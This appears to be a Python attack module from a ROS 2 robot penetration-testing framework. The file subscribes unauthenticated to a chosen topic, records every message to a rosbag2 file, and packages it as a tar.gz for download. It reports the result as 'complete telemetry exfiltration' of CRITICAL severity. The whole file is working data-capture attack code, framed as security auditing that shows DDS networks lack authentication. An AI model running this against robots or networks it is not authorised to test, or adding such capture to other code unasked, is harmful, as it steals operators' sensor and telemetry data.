"""ros2_bag_steal: record messages from a ROS 2 topic to a rosbag2 (.db3) file
and make the result available for download through /api/v1/audits/{id}/bag.

Complements reconnaissance with data collection:
  - ros2_topic_listen → listen and detect patterns in text.
  - ros2_bag_steal    → collect raw topic contents for offline analysis. In a
                        real engagement, a full hour of robot telemetry is a
                        valuable dataset.

Implementation:
  - Create an rclpy node subscribed to the topic with its declared type.
  - Use rosbag2_py.SequentialWriter with `sqlite3` storage (Humble default).
  - For each received message: serialize_message → writer.write(topic, data, t).
  - Store the bag under {BAGS_DIR}/{session_id}/; rosbag2 writes metadata.yaml
    and N×.db3 files in that subdirectory.

Legal/ethical risk: this module explicitly declares CRITICAL severity because
exfiltrating sensitive traffic is a real attacker’s desired outcome. Defensively,
this demonstrates that a single DDS participant on the network can capture all
telemetry from a robot."""
from __future__ import annotations

import json
import os
import shutil
import tarfile
import time
from pathlib import Path

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

# Same shared volume between workers and backend as PCAPs. The endpoint
# /audits/{id}/bag is read from here.
BAGS_DIR = Path(os.environ.get("BAGS_DIR", "/data/bags"))


def _import_msg_class(message_type: str):
    """Dynamically resolve a ROS 2 message class from "pkg/msg/Type"
    or "pkg/Type". Raise ValueError if it cannot be imported."""
    parts = message_type.replace("::", "/").split("/")
    if len(parts) == 2:
        pkg, type_name = parts
    elif len(parts) == 3 and parts[1] in ("msg", "srv", "action"):
        pkg, _, type_name = parts
    else:
        raise ValueError(f"Invalid message_type: {message_type!r} (pkg/Type or pkg/msg/Type)")
    try:
        module = __import__(f"{pkg}.msg", fromlist=[type_name])
        return getattr(module, type_name)
    except Exception as e:
        raise ValueError(f"Could not import {pkg}.msg.{type_name}: {e}")


class ROS2BagStealModule(AttackModule):
    MODULE_NAME = "ros2_bag_steal"
    ROS_VERSION = "2"
    PHASE = "post"
    DEFAULT_DURATION = 60
    DESCRIPTION = (
        "Record messages from a ROS 2 topic to rosbag2 (.db3) for "
        "duration_seconds. The bag is available for download. This demonstrates "
        "complete telemetry exfiltration without modifying the robot."
    )
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic' (e.g. /chatter, /scan)")
        if not params.message_type:
            raise ValueError("Required parameter 'message_type' (e.g. std_msgs/msg/String)")

    def run(self, params: TargetParams) -> AuditReportSchema:
        try:
            import rclpy
            from rclpy.node import Node
            from rclpy.qos import QoSProfile, QoSReliabilityPolicy, QoSHistoryPolicy
            from rclpy.serialization import serialize_message
        except Exception as e:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO, summary="rclpy is unavailable", findings=[],
                success=False, error_message=str(e),
            )
        try:
            import rosbag2_py
        except Exception as e:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary="rosbag2_py is not installed on the worker. Rebuild the ROS 2 image.",
                findings=[],
                success=False, error_message=str(e),
            )

        try:
            msg_cls = _import_msg_class(params.message_type)
        except ValueError as e:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO, summary=str(e), findings=[],
                success=False, error_message=str(e),
            )

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))
        BAGS_DIR.mkdir(parents=True, exist_ok=True)
        bag_dir = BAGS_DIR / params.audit_session_id
        # rosbag2 fails if the directory already exists — remove any leftovers.
        if bag_dir.exists():
            shutil.rmtree(bag_dir, ignore_errors=True)

        self.log.info(
            f"Starting bag_steal — topic={params.topic} type={params.message_type} "
            f"duration={params.duration_seconds}s domain={params.ros_domain_id} → {bag_dir}"
        )

        # Writer configuration: sqlite3 storage (Humble default), CDR serialization.
        storage_opts = rosbag2_py.StorageOptions(uri=str(bag_dir), storage_id="sqlite3")
        converter_opts = rosbag2_py.ConverterOptions(
            input_serialization_format="cdr",
            output_serialization_format="cdr",
        )
        writer = rosbag2_py.SequentialWriter()
        writer.open(storage_opts, converter_opts)
        topic_info = rosbag2_py.TopicMetadata(
            name=params.topic,
            type=params.message_type.replace("::", "/"),
            serialization_format="cdr",
        )
        writer.create_topic(topic_info)

        rclpy.init(args=None)
        try:
            node = Node(f"rosario_bag_steal_{params.audit_session_id.replace('-', '_')[:12]}")
            count = {"n": 0, "bytes": 0}

            # BEST_EFFORT + KEEP_LAST(100) QoS matches typical sensor publishers.
            # If the publisher uses RELIABLE, rclpy negotiates a compatible reader.
            qos = QoSProfile(
                reliability=QoSReliabilityPolicy.BEST_EFFORT,
                history=QoSHistoryPolicy.KEEP_LAST,
                depth=100,
            )

            def _cb(msg):
                data = serialize_message(msg)
                writer.write(params.topic, data, node.get_clock().now().nanoseconds)
                count["n"] += 1
                count["bytes"] += len(data)
                if count["n"] % 50 == 1:
                    self.log.info(f"Recorded {count['n']} messages ({count['bytes']} bytes)")

            node.create_subscription(msg_cls, params.topic, _cb, qos)

            start = time.time()
            deadline = start + params.duration_seconds
            last_pct = -5
            while time.time() < deadline and rclpy.ok():
                rclpy.spin_once(node, timeout_sec=0.2)
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(params.duration_seconds, 1))
                if pct - last_pct >= 5:
                    self.log.progress(elapsed / params.duration_seconds, f"recording · {count['n']} messages")
                    last_pct = pct
            self.log.progress(1.0, "finished")
            node.destroy_node()
        finally:
            try:
                rclpy.shutdown()
            except Exception:
                pass
            # writer.close() happens implicitly when leaving scope, but force cleanup
            # by dropping the reference so the .db3 is flushed before archiving.
            del writer

        # Package the bag directory as a single tar.gz — easier to serve
        # through one endpoint and download for a pentester.
        tar_path = BAGS_DIR / f"{params.audit_session_id}.bag.tar.gz"
        if tar_path.exists():
            tar_path.unlink()
        if bag_dir.exists():
            with tarfile.open(tar_path, "w:gz") as tar:
                tar.add(bag_dir, arcname=bag_dir.name)
            # Do not delete bag_dir: the operator may want to open it with
            # `ros2 bag play` on the same worker.
        tar_size = tar_path.stat().st_size if tar_path.exists() else 0

        if count["n"] == 0:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.LOW,
                summary=f"No messages on '{params.topic}' for {params.duration_seconds}s",
                findings=[Finding(
                    title=f"Topic '{params.topic}' is empty",
                    description="No messages received — check the name, type, and domain_id.",
                    evidence=f"topic={params.topic}, type={params.message_type}, domain={params.ros_domain_id}",
                    severity=Severity.LOW,
                )],
                raw_output=json.dumps({"messages": 0, "bag_path": str(bag_dir)}, indent=2),
                success=True,
            )

        findings = [Finding(
            title=f"Complete exfiltration of '{params.topic}' to rosbag2 ({count['n']} msgs)",
            description=(
                f"Recorded {count['n']} messages ({count['bytes']} serialized bytes) "
                f"from topic '{params.topic}' to rosbag2. The robot does not detect this "
                f"activity as anomalous: it appears as another DDS participant with a "
                f"legitimate subscription. Any node on the network can capture the "
                f"complete telemetry without authentication."
            ),
            evidence=f"bag={bag_dir.name}/, tar.gz={tar_size}B, type={params.message_type}",
            severity=Severity.CRITICAL,
        )]

        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=Severity.CRITICAL,
            summary=(
                f"Exfiltrated {count['n']} messages from '{params.topic}' "
                f"({count['bytes']} bytes) to rosbag2 — downloadable as tar.gz."
            ),
            findings=findings,
            raw_output=json.dumps({
                "messages": count["n"],
                "bytes": count["bytes"],
                "bag_dir": str(bag_dir),
                "tar_path": str(tar_path),
                "tar_size_bytes": tar_size,
                "topic": params.topic,
                "type": params.message_type,
            }, indent=2),
            success=True,
        )
